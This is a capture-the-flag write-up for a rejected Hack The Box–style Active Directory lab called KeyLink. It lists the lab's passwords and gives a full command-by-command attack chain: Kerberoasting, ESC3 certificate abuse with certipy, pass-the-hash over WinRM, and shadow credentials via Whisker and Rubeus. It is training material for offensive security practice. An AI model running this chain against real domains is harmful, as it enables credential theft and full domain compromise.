# KeyLink
Rejected Hack the box Active Directory machine with medium difficulty.

## VM Download Link
Note: This was made on VMWare
https://drive.google.com/drive/folders/1h5oEYipQlmSBVT7wDEh_lUWZbU4qpDiM?usp=sharing
Password to open zip: hackthebox

# Write-Up
# KeyLink

## Introduction

I built this box to teach an Active Directory takeover path that many red teams miss in the most realistic way that I could, while also keeping the CTF thrill. The path is: find exposed credentials, enumerate the domain and Kerberoast, dig deeper into AD and AD CS, abuse an ESC3 vulnerability, escalate to Manije.M who has WriteProperty on msDS-KeyCredentialLink domain-wide, then use the KCL write misconfiguration to add shadow credentials and take the domain. I tend to focus on underrated, practical misconfigs that chain into full compromise for example the shadow credentials attack.

## Info for HTB

### Access

Passwords:

| User       | Password             | Meant to be cracked? |
| ---------- | -------------------- | -------------------- |
| Docs-svc   | I<3Macros            | yes                  |
| DevOps-svc | Password1234         | yes                  |
| Manije.M   | rw9jnX5ChR           | no                   |
| Tony.K     | Keylink.Jahngooz1234 | no                   |

### Key Processes

Normal Domain Controller services, smb running with anonymous access. an IIS server that **doesnt** work.
### Automation / Crons

What it does: A Windows service named ProgramExecutor runs every 5 minutes and executes any program found in a specified folder. Why: It provides a controlled, repeatable way for players to gain an initial user shell (foothold) by dropping a payload into that folder. How: The service scans the folder on a 5-minute interval and launches discovered executables/scripts under a user context. How it runs: Installed as a standard Windows service set to Automatic start.
### Firewall Rules

there are exceptions for the folders on microsoft defender:
C:\Shares\DevOps\Internal-tools
C:\Shares\DevOps\Uploads
### Docker
N/A

### Other


# Writeup
# Enumeration

Nmap
```bash
nmap -sS -sCV -T4 -vv --min-rate 1000 -A -p- 192.168.31.148 -oA nmap-full-scan
```
```Bash
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 128 Simple DNS Plus
80/tcp    open  http          syn-ack ttl 128 Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: 403 - Forbidden: Access is denied.
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE 
88/tcp    open  kerberos-sec  syn-ack ttl 128 Microsoft Windows Kerberos (server time: 2025-10-26 01:06:29Z)
135/tcp   open  msrpc         syn-ack ttl 128 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 128 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 128 Microsoft Windows Active Directory LDAP (Domain: keylink.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=KeyLink-DC.keylink.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:KeyLink-DC.keylink.htb
| Issuer: commonName=KEYLINK-DC-CA/domainComponent=keylink
<SNIP>
445/tcp   open  microsoft-ds? syn-ack ttl 128
464/tcp   open  kpasswd5?     syn-ack ttl 128
593/tcp   open  ncacn_http    syn-ack ttl 128 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 128 Microsoft Windows Active Directory LDAP (Domain: keylink.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=KeyLink-DC.keylink.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:KeyLink-DC.keylink.htb
| Issuer: commonName=KEYLINK-DC-CA/domainComponent=keylink
<SNIP>
3268/tcp  open  ldap          syn-ack ttl 128 Microsoft Windows Active Directory LDAP (Domain: keylink.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=KeyLink-DC.keylink.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:KeyLink-DC.keylink.htb
| Issuer: commonName=KEYLINK-DC-CA/domainComponent=keylink
|<SNIP>
3269/tcp  open  ssl/ldap      syn-ack ttl 128 Microsoft Windows Active Directory LDAP (Domain: keylink.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-10-26T01:08:01+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=KeyLink-DC.keylink.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:KeyLink-DC.keylink.htb
| Issuer: commonName=KEYLINK-DC-CA/domainComponent=keylink
<SNIP>
5357/tcp  open  http          syn-ack ttl 128 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Service Unavailable
5985/tcp  open  http          syn-ack ttl 128 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 128 .NET Message Framing
49666/tcp open  msrpc         syn-ack ttl 128 Microsoft Windows RPC
49680/tcp open  ncacn_http    syn-ack ttl 128 Microsoft Windows RPC over HTTP 1.0
49681/tcp open  msrpc         syn-ack ttl 128 Microsoft Windows RPC
49683/tcp open  msrpc         syn-ack ttl 128 Microsoft Windows RPC
49684/tcp open  msrpc         syn-ack ttl 128 Microsoft Windows RPC
49697/tcp open  msrpc         syn-ack ttl 128 Microsoft Windows RPC
49702/tcp open  msrpc         syn-ack ttl 128 Microsoft Windows RPC
50071/tcp open  msrpc         syn-ack ttl 128 Microsoft Windows RPC
MAC Address: 00:0C:29:E6:61:BB (VMware)
<SNIP>
Host script results:
| smb2-time: 
|   date: 2025-10-26T01:07:22
|_  start_date: N/A
| nbstat: NetBIOS name: KEYLINK-DC, NetBIOS user: <unknown>, NetBIOS MAC: 00:0c:29:e6:61:bb (VMware)
| Names:
|   KEYLINK-DC<20>       Flags: <unique><active>
|   KEYLINK-DC<00>       Flags: <unique><active>
|   KEYLINK<00>          Flags: <group><active>
|   KEYLINK<1c>          Flags: <group><active>
|   KEYLINK<1b>          Flags: <unique><active>
| Statistics:
|   00:0c:29:e6:61:bb:00:00:00:00:00:00:00:00:00:00:00
|   00:00:00:00:00:00:00:00:00:00:00:00:00:00:00:00:00
|_  00:00:00:00:00:00:00:00:00:00:00:00:00:00
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled and required
|_clock-skew: mean: 0s, deviation: 0s, median: 0s
<SNIP>

Network Distance: 1 hop
TCP Sequence Prediction: Difficulty=257 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: KEYLINK-DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

The host is a DC for `KEYLINK.htb`. SMB is up (signing required). WinRM (`5985`) is open.

List shares anonymously:
```bash
smbclient -N -L \\\\192.168.31.148\\
```
![image](assets/smbclientlist.png)

Access `Public` anonymously and pull the macro doc:
```bash
smbclient \\\\192.168.31.148\\Public\\ -N
```
![Image](assets/smbclientgetOnBoarding.png)

Inspect macros:
```bash
olevba OnBoarding.docm
```
![Image](assets/listmacros.png)
Find an XOR’d string and a likely key. Decrypt via any XOR tool.
![Image](assets/decryptxor.png)

# Foothold

Decryption throws **credentials for `Docs-svc`**.
![Image](assets/decryptxor2.png)

Enumerate AD with BloodHound:
```Bash
bloodhound-python -d keylink.htb -u 'Docs-svc' -p 'I<3Macros' -c All -ns 192.168.31.148
```
![Image](assets/bloodhounddump.png)

Mark `Docs-svc` as **Owned** and check Kerberoastable users.
![Image](assets/kerberoastlist.png)

# Lateral Movement
Kerberoast:
```Bash
impacket-GetUserSPNs -request KEYLINK.htb/Docs-svc:'I<3Macros' -dc-ip 192.168.31.148
```
![Image](assets/getkrbhash.png)

Save TGS to `hash.txt` and crack:
```Bash
hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt -O
```
![Image](assets/crackhash.png)
Obtain creds for **DevOps-svc**.

#### Enumerate AD CS:
We now enumerate with the certifications using certipy.
```Bash
certipy-ad find -u DevOps-svc@Keylink.htb -p 'Password1234' -dc-ip 192.168.31.148 -ldap-scheme ldap
```
![Image](assets/listtemplates.png)

Identify vulnerable template which shows the ESC3 vulnerability:
```Bash
grep -i vuln -A1 20251024104156_Certipy.txt
```
![Image](assets/checkvulnerability.png)

We can request a certificate for ourselves, then use it to request a certificate on behalf of another user.
```Bash
certipy-ad -debug req -u DevOps-svc@keylink.htb -p Password1234 -dc-ip 192.168.31.148 -target KEYLINK-DC.keylink.htb -template UserAUTH -ca KEYLINK-DC-CA
```
![Image](assets/userauthcert.png)

But which user do we request a certification on the behalf of?
![Image](assets/crackwho.png)

![Image](assets/bloodhoundkclinfo.png)

`Manije.M` is over permissioned, having write to 
msDS-KeyCredentialLink attribute of the whole domain, using the SignedUser certificate template we will now request a certificate on behalf of her using the .pfx file we just retrieved.
```Bash
certipy-ad -debug req -u DevOps-svc@keylink.htb -p Password1234 -dc-ip 192.168.31.148 -target KEYLINK-DC.keylink.htb -template SignedUser -ca KEYLINK-DC-CA -on-behalf-of 'KEYLINK\Manije.M' -pfx devops-svc.pfx 
```
![Image](assets/reqonbehalfmanije.png)

Authenticate with the issued **Manije.M** cert to get her NTLM:
```Bash
certipy-ad auth -pfx manije.m.pfx -ldap-scheme ldap -dc-ip 192.168.31.148
```
![Image](assets/authmanijehash.png)
We now have the NTLM hash of manije.m.

2 ways to exploit,
- use `pywhisker` from [here](https://github.com/ShutdownRepo/pywhisker)
- use `Whisker.exe` from [Here](https://github.com/ErfanKeyhani-1/Whisker.exe-COMPILED/releases/download/Whisker/Whisker.exe)

```Bash
evil-winrm -u manije.m -k manije.m.pfx -i 192.168.31.148 -H 1879375089419E52BEF14A8F2C0D4139
```
![Image](assets/manijeevilwinrm.png)
we can also get the first flag here:
- C:\Users\Manije.M\Desktop\user.txt


we use `evil-winrm`'s Upload() function to upload whisker.exe from our binaries folder.
![Image](assets/uploadwhisker.png)

# Privilege Escalation

We can add shadow credentials to an admin of choice by:
```Bash
./Whisker.exe add /target:Gabriel.I
```
![Image](assets/whiskerexploit.png)

Use `Rubeus` to request a TGT with the new key, extract creds/accept ticket:
![Image](assets/uploadrubeus.png)
![Image](assets/rubeuscommand.png)
```Bash
Rubeus.exe asktgt /user:Gabriel.I /certificate:<CERTBLOB> /password:"<PASS>" /domain:KEYLINK.htb /dc:KEYLINK-DC.KEYLINK.htb /getcredententials /show /ptt
```
![Image](assets/rubeusoutput.png)

With `Gabriel.I` now controlled, use WinRM to access the host and retrieve the final flag.
in C:\Users\AdministrationCouncil\root.txt
![Image](assets/getadminshell.png)


